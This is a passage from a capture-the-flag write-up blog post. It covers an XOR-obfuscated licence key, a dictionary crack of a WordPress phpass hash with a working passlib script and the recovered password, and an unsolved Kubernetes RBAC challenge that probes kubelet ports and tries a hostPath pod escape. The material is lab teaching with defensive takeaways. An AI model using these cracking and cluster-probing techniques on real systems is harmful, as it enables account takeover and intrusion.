print(bytes(b ^ 0x5A for b in lic[:15]).decode())   # licence key
print(bytes(b ^ 0x37 for b in flag[:30]).decode())  # flag
```

![The decode script's output: licence key and flag, both readable](/assets/img/posts/2026-12-26-rectf26-writeups/license-02-decoded.png)

### Exploitation
Worth confirming the recovered key actually works rather than trusting static analysis alone. Running the binary inside a Unicorn emulator, faking just the handful of libc calls it needs (`printf`, `fgets`, `strcmp`), with the decoded key as input confirms it:

![The emulator confirming the key is valid and printing the flag](/assets/img/posts/2026-12-26-rectf26-writeups/license-03-valid-run.png)

### Flag
```
rectf26{x0r_15_n0t_3ncrypt10n}
```
Licence key: `n0t3b00k_acc3ss`

### Key Takeaways
A fixed single-byte XOR key is reversible the moment anyone finds it, and with only 256 possible values, blind brute-force gets there fast even without static analysis. The licence checker necessarily holds everything it needs to check a key, which means it necessarily holds everything needed to derive one. There's no way to ship a self-contained offline check that can't eventually be read back out of the binary performing it. Leaving function names unstripped sped this one up; stripping them would have cost minutes, not changed the outcome.

---

## wordpress_editor (Crypto — phpass crack)
Handout: one WordPress password hash (`wp_users.txt`), the top 5000 entries of rockyou (`words.txt`), no live instance at all; this one's entirely offline.

### Enumeration
```
editor:$P$8b89m.LK8j0xs7NhutehC.wvAC0hSN0
```

The README spells out the password's shape: a word from the wordlist, followed directly by one punctuation character from `! @ # $`, no separator.

![The handout: README, wordlist, and the single phpass hash](/assets/img/posts/2026-12-26-rectf26-writeups/wp-01-handout.png)

### Analysis
`$P$` marks this as a phpass hash, the scheme WordPress has used since version 2.5 for `wp_users.user_pass`. The character right after `$P$` is a single itoa64-encoded digit giving the iteration count as a power of two. Here that's `8`, which decodes to 2^10, 1,024 MD5 rounds per guess.

That number matters. A normal, untouched WordPress install defaults to 2^16, 65,536 rounds. This hash was weakened to 64 times less work per guess, which is why a plain CPU loop gets through the whole candidate list in under a second with no GPU needed.

Search space: 5,000 words times 4 punctuation marks, 20,000 candidates total.

![Decoding the $P$ hash prefix: iteration count, salt, hash output](/assets/img/posts/2026-12-26-rectf26-writeups/wp-02-format.png)

### Exploitation
`passlib` already ships a correct, tested `phpass.verify()` that parses the iteration count and salt straight out of the hash string. No need to hand-roll the MD5 loop:

```python
from passlib.hash import phpass

h = open("wp_users.txt").read().strip().split(":")[1]
words = open("words.txt").read().splitlines()

for w in words:
    for c in "!@#$":
        cand = w + c
        if phpass.verify(cand, h):
            print("FOUND:", cand)
            raise SystemExit
```

```
FOUND: falcon! after 8513 tries
```

![passlib cracking the hash and landing on falcon!](/assets/img/posts/2026-12-26-rectf26-writeups/wp-03-crack.png)

### Flag
The password itself is the answer for this one, no `rectf26{...}` wrapper, no instance to feed it into:
```
falcon!
```

### Key Takeaways
phpass isn't broken as an algorithm. The weakness here is entirely in the parameters: a deliberately low iteration count and a predictable password shape (dictionary word plus a single symbol from a known set) compound into something a laptop finishes almost instantly. Never drop a password hash's work factor below the algorithm's recommended default, and a word followed by one symbol from a small fixed set is exactly the first pattern any wordlist cracker tries.

---

## monitoring_matters (Kubernetes — unsolved)
Included for the trail, not the flag. This one didn't get solved.

A per-team Kubernetes instance hands over starting credentials through an unauthenticated read of a ConfigMap in `kube-public`:

```
GET /api/v1/namespaces/kube-public/configmaps/breach
```

That configmap holds a full kubeconfig for a scoped service account, `system:serviceaccount:tenant-a:tenant-dev`. Querying `SelfSubjectRulesReview`, the Kubernetes-native way to ask what you're actually allowed to do instead of guessing, showed this identity could create, delete, get, list, and watch pods, services, and configmaps inside its own `tenant-a` namespace. Nothing else: no secrets, no `pods/exec`, no cluster-scoped permissions at all.

A few things got tried, and where each one stopped:
- A pod with a `hostPath` volume mounting `/` got rejected outright: PodSecurity's "baseline" policy blocks hostPath volumes entirely.
- The node's kubelet API — its IP came free through the Downward API's `status.hostIP`, no `nodes` permission needed — had port `10255` not even listening, and port `10250` returned a `403` once authenticated with the service account's own token. The node authorizer checked RBAC for `nodes/proxy` and correctly said no.
- A second namespace, `shoploot-u2559`, leaked through the pod's own `/etc/resolv.conf` search domains. `SelfSubjectRulesReview` against it came back empty, and none of the obvious service-name guesses resolved via DNS there either.

Stopped at that point rather than keep brute-forcing hostnames against a namespace that might belong to a different team's own provisioned instance on the same shared cluster, rather than being part of this challenge at all. If anyone's solved it, I'd like to know what the intended path was.

### Key Takeaways
`SelfSubjectRulesReview` is worth running first on any Kubernetes RBAC challenge; it answers exactly what you're allowed to do instead of finding out one `403` at a time. And PodSecurity closing off `hostPath` is a good reminder that being able to create pods doesn't automatically mean reading the host filesystem anymore, not on a cluster configured with any care.

---

**Disclaimer:** I was feeling way too lazy to format and write all of this by hand, so this write-up was put together with Claude Code off my own notes, terminal output, and screenshots from actually solving the challenges.

![Too lazy to do anything](/assets/img/posts/2026-12-26-rectf26-writeups/lazy-disclaimer.gif)
<a href="https://pixabay.com/gifs/cat-kitten-black-cats-sleep-nap-20104/"></a>
